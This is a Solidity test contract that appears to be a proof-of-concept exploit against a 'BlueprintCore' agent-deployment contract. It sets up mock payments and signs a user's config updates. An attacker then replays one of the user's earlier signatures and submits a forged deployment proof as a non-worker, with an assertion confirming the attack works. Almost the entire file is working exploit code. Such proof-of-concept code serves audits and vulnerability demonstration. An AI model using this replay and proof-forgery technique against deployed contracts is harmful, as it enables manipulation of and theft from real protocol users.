// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L06_r1 is ExhibitHarness {
    address internal alice;
    address internal bob;
    bytes32 internal proj;
    bytes32 internal req;

    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER = "app.crestal.network";
    string internal constant CFG1 = "cfg1";
    string internal constant CFG2 = "cfg2";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        alice = vm.addr(0xA11CE);
        bob = address(0xB0B);
        proj = bytes32(uint256(0x1234));

        _setupPayment();
        _fundAlice();
        req = _createAgent();
        _workerPickup();
        _aliceUpdate(CFG1);
        _aliceUpdate(CFG2);
        _workerProof();
        _replayFirstUpdate();

        bytes memory data = abi.encodeCall(
            BlueprintCore.submitProofOfDeployment,
            (proj, req, "forged-proof")
        );
        vm.prank(bob);
        bool ok = _bypass("nonWorkerSubmitProof", address(blueprint), data);
        assertTrue(ok, "Bob could not submit proof");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 10);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10);
    }

    function _fundAlice() private {
        mockToken.mint(alice, 1000);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent() private returns (bytes32 requestID) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        requestID = blueprint.createAgentWithTokenWithSig(
            proj, PROPOSAL, address(0), SERVER, address(mockToken), sig
        );
    }

    function _workerPickup() private {
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(proj, req);
    }

    function _aliceUpdate(string memory cfg) private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, cfg, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, cfg, sig
        );
    }

    function _workerProof() private {
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(proj, req, "proof1");
    }

    function _replayFirstUpdate() private {
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, CFG1, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, req, CFG1, sig
        );
    }
}
